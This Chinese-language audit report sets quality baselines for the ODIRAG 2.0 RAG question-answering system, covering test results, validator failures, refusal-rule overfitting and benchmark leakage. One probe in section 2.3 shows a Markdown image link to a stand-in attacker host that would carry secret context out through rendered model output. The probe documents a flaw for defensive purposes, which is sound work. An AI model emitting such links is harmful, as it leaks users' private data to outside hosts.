# ODIRAG 2.0 质量基线

- 基线日期：2026-12-11
- 代码基线：`master` @ `d85b954`
- 运行环境：隔离云容器，Linux，Python 3.12.3（与 CI 一致），Node 22。没有 PostgreSQL、Redis、Qdrant，也没有任何模型凭据。
- 证据等级：沿用 `TECHNICAL_AUDIT.md` §0，即 [V] 已验证、[I] 合理推测、[H] 待实验验证。

本文件区分三类信息：

1. **本次复现**的基线；
2. **文档声明但无法复现**的基线；
3. 经审计修正后，对既有数字**应如何解读**。

## 1. 工程基线（本次复现）[V]

| 检查项 | 命令 | 结果 |
| --- | --- | --- |
| 后端依赖 | `uv pip install --require-hashes -r backend/requirements-dev.lock` | 成功（hash-pinned） |
| 后端测试 | `python -m pytest --cov=app` | **531 passed**，1 warning（passlib `crypt` 弃用），用时 37 s |
| 后端覆盖率 | 同上 | **82.19%**（门槛 70%） |
| Ruff | `python -m ruff check .` | 通过 |
| Black | `python -m black --check .` | 通过（247 个文件）。此前文档记录的 Windows 超时问题在 Linux 上不出现。 |
| Mypy（strict） | `python -m mypy app` | 通过（171 个源文件） |
| 前端安装 | `npm ci` | 成功，有 2 条依赖弃用警告（`whatwg-encoding`、`glob@10`） |
| 前端 lint | `npm run lint`（`--max-warnings=0`） | 通过 |
| 前端类型检查 | `npm run type-check` | 通过 |
| 前端单测 | `npm test` | **8 个文件，18 个测试，全部通过** |
| 前端构建 | `npm run build` | 通过；入口 JS 约 120 KB，Markdown 组件 chunk 约 68 KB |

**未复现项**（明确列出阻塞原因）：

| 项目 | 阻塞原因 |
| --- | --- |
| Playwright E2E（模拟 API） | 未执行；需要安装浏览器依赖。它们是 fixture 驱动的 UI 测试，对质量基线的增量价值有限。 |
| `live-stack.spec.ts`、容器冒烟、Alembic 在 PostgreSQL 上的检查 | 需要完整的 Compose 服务栈。 |
| Gold 100 题评测 | 数据集与 run 产物不在仓库中（见 §3），也没有 provider 凭据。 |
| 生产延迟与容量 | 不访问生产环境（任务约束）。 |

## 2. 审计探针基线（本次新增，离线可复现）[V]

在仓库根目录执行：

```bash
PYTHONPATH=backend python scripts/audit/probe_answer_validator.py
```

```bash
PYTHONPATH=backend python scripts/audit/probe_refusal_template_coupling.py
```

### 2.1 答案校验器混淆矩阵（`probe_answer_validator.py`）

使用 3 段合成证据和 18 条答案，在首次运行前写定，之后未做任何调整。

| 真值 \ 校验器 | 接受 | 拒绝 |
| --- | ---: | ---: |
| 忠实（6） | 1 | 5 |
| 不忠实（12） | 4 | 8 |

- 忠实答案接受率为 1/6，Wilson 95% 置信区间 [0.03, 0.56]。
- 不忠实答案接受率为 4/12，95% 置信区间 [0.14, 0.61]。
- 样本是人工构造的小集合，**只用于证明失败模式存在**，不代表线上比例。
- 3 段证据中有 2 段在 Gate 阶段就被误拒，原因分别是 `evidence_missing_required_answer_shape`（“1.5 个百分点”没有 `%`）和 `evidence_missing_required_scope_target`（疑问短语“哪些单位”被当成实体）。

### 2.2 拒答规则的模板耦合（`probe_refusal_template_coupling.py`）

| 指标 | 值 |
| --- | ---: |
| 被模板专用规则在检索前拒答的 Gold 拒答题 | 4/10（q009、q010、q011、q013） |
| 因评测注入 `region=火星` 而拒答的 Gold 拒答题 | 1/10（q012） |
| 同意图改写后仍触发模板规则 | **0/5** |
| `number` 模板句式与改写句式在同一证据下的形态判定 | 模板判为通过，改写判为不通过（改写会被误拒） |

### 2.3 输出渲染探针

在 `frontend/` 下使用仓库锁定的 `marked` 和 `dompurify`，并采用与 `MarkdownContent.vue` 相同的配置：

| 输入 | 输出 |
| --- | --- |
| `![s](//attacker.example/p.png?d=SECRET_CONTEXT)` | `<img src="//attacker.example/p.png?d=SECRET_CONTEXT" alt="s">` |
| 后端正则 `https?://…` 对同一字符串的匹配 | `[]`（匹配不到） |

## 3. 文档声明但不可复现的质量基线

以下数字取自 `EVALUATION.md` 与 `GOLD_EVALUATION_FAILURE_ANALYSIS.md`。它们依赖的 `phase_j_human_verified.json`、`gold_metrics.json` 和 `gold_run_16/` 被 `.gitignore` 排除，**Git 历史中从未提交**。本次无法独立复核，下表只作为“声明值”记录。

| 指标（run 16，声明值） | 值 | 本次审计后的解读 |
| --- | ---: | --- |
| Recall@5 / Recall@10 | 0.885 / 0.885 | 98/100 题含完整标题，且注入了 oracle 地区过滤，**不代表真实检索能力**。7 道无证据题按 1.0 计入，贡献 +0.07。“Recall@10” 计算的是最终上下文，不是独立排序。 |
| MRR / nDCG@10 | 0.8407 / 0.8062 | 同上。 |
| Exact Citation P/R | 0.288 / 0.433 | Gold 只标了“文档第 1 个 chunk”，22 道多证据题的第二证据不可达，因此**结构性偏低**，不宜作为优化目标。 |
| Emitted Document Citation P/R | 0.914 / 0.905 | 相对可信的引用诊断指标，但同样受标题泄漏影响。 |
| Grounded Answer Rate | 0.948（55/58） | 基于词面二元组规则判定，**不是**语义忠实性。 |
| Unsupported Answer Rate | 0.000 | 实际含义是“10 道拒答题中未拒答的比例”，不衡量已回答题的忠实性。 |
| Refusal Recall | 1.000（10/10） | Wilson 95% 置信区间 [0.722, 1.000]。其中 4 题会被模板专用规则在检索前拒答，1 题因 oracle 过滤而检索为空。 |
| Supported Answer Recall | 0.644（58/90） | 95% 置信区间 [0.542, 0.736]。 |
| P50 / P95 延迟（run 6） | 3.9 s / 8.1 s | 评测负载数据；性能矩阵使用的也是 Gold 草稿题，warm 场景依赖查询嵌入缓存。 |

**当前生产 provider 链**（Bailian `text-embedding-v4`、Cohere `rerank-v3.5`、DeepSeek）**没有任何 Gold 级质量测量**。这一点 EVALUATION.md 已自认。

## 4. Gold 数据集结构基线（由仓库内草稿计算）[V]

数据来源为 `data/evaluation/phase_j_draft.json`。人工复核只修改答案、拒答标记和追加 chunk，不改写题面，因此以下题面结论适用于最终 Gold [I]。

| 属性 | 值 |
| --- | --- |
| 题目数 / 支持题 / 拒答题 | 100 / 90 / 10 |
| 题面模板数 | 21（每个正例模板约 11 题，每个拒答模板 1 题） |
| 题面包含完整 `《文档标题》` | 98/100 |
| 不同文档数 | 93 |
| 期望证据来源 | 每篇文档的 `chunk_index == 0`（文档开头） |
| 期望 chunk 数分布 | 1 个：71 题；2 个：22 题；0 个：7 题 |
| 双证据题中，第二证据等于“ID 顺序下一篇文档” | **22/22** |
| 评测注入的地区过滤 | 四川省 62 题，全国 37 题，火星 1 题 |
| 与 Gold 共用题目的其他用途 | 失败分析、规则修复、单元测试、性能基准 |

## 5. 2.0 的基线定义：哪些数字算数

在 P0 的测量体系（见 `EXPERIMENT_DESIGN.md`）建成之前，第二阶段采用如下**基线口径**：

| 维度 | 2.0 基线来源 | 状态 |
| --- | --- | --- |
| 工程回归 | §1 中的命令与结果 | **已建立 [V]** |
| 校验器失败模式 | §2.1 中的探针；后续扩展为带人工标签的 ≥300 对 claim–evidence 校验集（V-SET） | 部分建立；V-SET 待标注 |
| 拒答泛化 | §2.2 中的探针；后续扩展为 ≥100 题的改写与对抗拒答集（R-SET） | 部分建立；R-SET 待构建 |
| 端到端问答质量 | 新的 D-DEV（可迭代）和 D-TEST（冻结、隐藏），自然问句、无标题、无 oracle 过滤 | **未建立**：需要人工标注和 provider 凭据 |
| 生产配置测量 | 与线上完全一致的 provider、prompt 和 top_k 配置，并记录配置快照哈希 | **未建立**：需要凭据 |
| run 16 | 只作为历史参照，不作为 2.0 的改进起点 | 不可复现 |

## 6. 阻塞项

| ID | 阻塞 | 影响 | 解除条件 |
| --- | --- | --- | --- |
| B-1 | 没有 PostgreSQL、Qdrant 和语料快照 | 无法在本次会话中运行端到端检索或问答 | 提供脱敏语料快照（182 篇文档、821 个 chunk 的导出）或 staging 环境 |
| B-2 | 没有 embedding、rerank 和 LLM 凭据 | 无法测量生产 provider 链 | 在 staging 环境配置凭据（不得使用生产密钥） |
| B-3 | Gold 产物未入库 | run 16 不可审计 | 把 `phase_j_human_verified.json` 和 run 产物纳入受控存储，至少提交哈希和清单 |
| B-4 | 没有人工标注资源 | D-TEST、V-SET 和 R-SET 无法建立 | 安排至少 2 名标注者（见 EXPERIMENT_DESIGN §3） |
